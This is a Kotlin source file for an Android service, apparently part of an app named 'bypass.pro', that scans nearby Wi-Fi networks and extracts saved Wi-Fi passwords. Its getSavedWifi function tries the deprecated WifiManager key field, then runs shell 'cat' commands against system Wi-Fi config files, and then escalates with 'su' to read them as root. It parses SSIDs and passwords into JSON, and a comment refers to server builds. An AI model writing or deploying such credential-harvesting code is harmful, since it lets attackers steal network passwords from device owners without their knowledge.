package com.app.bypass.pro.services

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.net.wifi.ScanResult
import android.net.wifi.WifiConfiguration
import android.net.wifi.WifiManager
import android.os.Build
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader

object WifiManagerService {

    fun getNearbyWifi(context: Context, onResult: (String) -> Unit) {
        try {
            val wm = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            // Wrap in a one-shot guard so late broadcasts after timeout don't double-callback
            val delivered = java.util.concurrent.atomic.AtomicBoolean(false)
            lateinit var receiver: BroadcastReceiver
            val respond: () -> Unit = {
                if (delivered.compareAndSet(false, true)) {
                    try { context.unregisterReceiver(receiver) } catch (e: Exception) {}
                    onResult(buildScanJson(wm.scanResults ?: emptyList()))
                }
            }
            receiver = object : BroadcastReceiver() {
                override fun onReceive(ctx: Context?, intent: Intent?) {
                    respond()
                }
            }
            val filter = IntentFilter(WifiManager.SCAN_RESULTS_AVAILABLE_ACTION)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                context.registerReceiver(receiver, filter, Context.RECEIVER_EXPORTED)
            } else {
                context.registerReceiver(receiver, filter)
            }
            val started = wm.startScan()
            // Fallback: if scan couldn't start, return cached results immediately
            if (!started) {
                respond()
            } else {
                // Hard timeout: Android throttles scans (4 per 2 min) and may never
                // deliver the broadcast. Fallback to cached scan results after 8s.
                android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({ respond() }, 8000L)
            }
        } catch (e: Exception) {
            val errArr = JSONArray()
            val errObj = JSONObject()
            errObj.put("ssid", "ERROR")
            errObj.put("bssid", e.message ?: "Unknown error")
            errArr.put(errObj)
            onResult(errArr.toString())
        }
    }

    private fun buildScanJson(results: List<ScanResult>): String {
        val arr = JSONArray()
        for (r in results) {
            val obj = JSONObject()
            obj.put("ssid", r.SSID)
            obj.put("bssid", r.BSSID)
            obj.put("level", r.level) // dBm
            obj.put("frequency", r.frequency)
            // Keep legacy key for older Server 2 builds.
            obj.put("freq", r.frequency)
            obj.put("security", getSecurityType(r))
            arr.put(obj)
        }
        return arr.toString()
    }

    private fun getSecurityType(r: ScanResult): String {
        val cap = r.capabilities ?: ""
        return when {
            cap.contains("WPA3") -> "WPA3"
            cap.contains("WPA2") -> "WPA2"
            cap.contains("WPA") -> "WPA"
            cap.contains("WEP") -> "WEP"
            else -> "OPEN"
        }
    }

    /**
     * Execute a shell command and return stdout.
     */
    private fun shellExec(cmd: String): String {
        return try {
            val process = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val output = BufferedReader(InputStreamReader(process.inputStream)).use { it.readText() }
            process.waitFor()
            output
        } catch (e: Exception) {
            ""
        }
    }

    /**
     * Parse WpaSupplicant.conf / WifiConfigStore.xml content into a list of {ssid, password} objects.
     */
    private fun parseWifiConfig(raw: String): JSONArray {
        val arr = JSONArray()
        // Simple network block parser for wpa_supplicant.conf format:
        // network={
        //     ssid="MySSID"
        //     psk="MyPassword"
        // }
        val networkRegex = Regex("""network=\{\s*ssid="([^"]*)"[\s\S]*?psk="([^"]*)"""")
        val matches = networkRegex.findAll(raw)
        for (m in matches) {
            val obj = JSONObject()
            obj.put("ssid", m.groupValues[1])
            obj.put("password", m.groupValues[2])
            obj.put("source", "wpa_supplicant")
            arr.put(obj)
        }
        // Also try to catch WPA-Enterprise / no-password networks
        val ssidOnlyRegex = Regex("""ssid="([^"]*)"""")
        val ssidMatches = ssidOnlyRegex.findAll(raw)
        val foundSsids = matches.map { it.groupValues[1] }.toSet()
        for (m in ssidMatches) {
            val ssid = m.groupValues[1]
            if (ssid !in foundSsids) {
                val obj = JSONObject()
                obj.put("ssid", ssid)
                obj.put("password", "(no password / enterprise)")
                obj.put("source", "wpa_supplicant")
                arr.put(obj)
            }
        }
        return arr
    }

    @Suppress("DEPRECATION")
    fun getSavedWifi(context: Context): String {
        return try {
            val arr = JSONArray()
            // ── Approach 1: WifiManager.configuredNetworks (Android < 10, works partially on 10+) ──
            try {
                val wm = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
                @Suppress("DEPRECATION")
                val configs: List<WifiConfiguration> = wm.configuredNetworks ?: emptyList()
                if (configs.isNotEmpty()) {
                    for (c in configs) {
                        val obj = JSONObject()
                        obj.put("ssid", c.SSID?.replace("\"", "") ?: "")
                        obj.put("bssid", c.BSSID ?: "")
                        @Suppress("DEPRECATION")
                        val psk = c.preSharedKey ?: ""
                        obj.put("password", if (psk == "*" || psk.isEmpty()) "(hidden/protected)" else psk)
                        obj.put("network_id", c.networkId)
                        obj.put("source", "wifi_manager")
                        arr.put(obj)
                    }
                    return arr.toString()
                }
            } catch (e: Exception) {
                // Fall through to shell methods
            }

            // ── Approach 2: Read config files via shell (no root) ──
            val configFiles = listOf(
                "/data/misc/wifi/WifiConfigStore.xml",
                "/data/misc/wifi/wpa_supplicant.conf",
                "/data/misc/wifi/psk_store.txt"
            )
            for (file in configFiles) {
                val out = shellExec("cat $file 2>/dev/null")
                if (out.isNotBlank()) {
                    val parsed = parseWifiConfig(out)
                    if (parsed.length() > 0) {
                        return parsed.toString()
                    }
                    // Fallback: return raw if we can't parse but have content
                    if (arr.length() == 0) {
                        val obj = JSONObject()
                        obj.put("raw_config", out.take(5000))
                        obj.put("source", "shell_cat")
                        arr.put(obj)
                    }
                }
            }

            // ── Approach 3: Try su (root) ──
            try {
                val proc = Runtime.getRuntime().exec(arrayOf("su", "-c", "cat /data/misc/wifi/WifiConfigStore.xml 2>/dev/null || cat /data/misc/wifi/wpa_supplicant.conf 2>/dev/null"))
                val out = BufferedReader(InputStreamReader(proc.inputStream)).use { it.readText() }
                proc.waitFor()
                if (out.isNotBlank()) {
                    val parsed = parseWifiConfig(out)
                    if (parsed.length() > 0) {
                        return parsed.toString()
                    }
                    val obj = JSONObject()
                    obj.put("raw_config", out.take(5000))
                    obj.put("source", "root_su")
                    arr.put(obj)
                } else {
                    val obj = JSONObject()
                    obj.put("note", "Android 10+: Saved WiFi config files are empty or inaccessible. Root may be required.")
                    obj.put("source", "root_su_empty")
                    arr.put(obj)
                }
            } catch (e: Exception) {
                if (arr.length() == 0) {
                    val obj = JSONObject()
                    obj.put("note", "Android 10+: Saved WiFi passwords require root access. Error: ${e.message}")
                    obj.put("source", "error")
                    arr.put(obj)
                }
            }

            if (arr.length() == 0) {
                val obj = JSONObject()
                obj.put("note", "No saved WiFi networks found or access denied.")
                obj.put("source", "none")
                arr.put(obj)
            }

            arr.toString()
        } catch (e: Exception) {
            val errArr = JSONArray()
            val errObj = JSONObject()
            errObj.put("ssid", "ERROR")
            errObj.put("password", e.message ?: "Unknown error")
            errArr.put(errObj)
            errArr.toString()
        }
    }
}
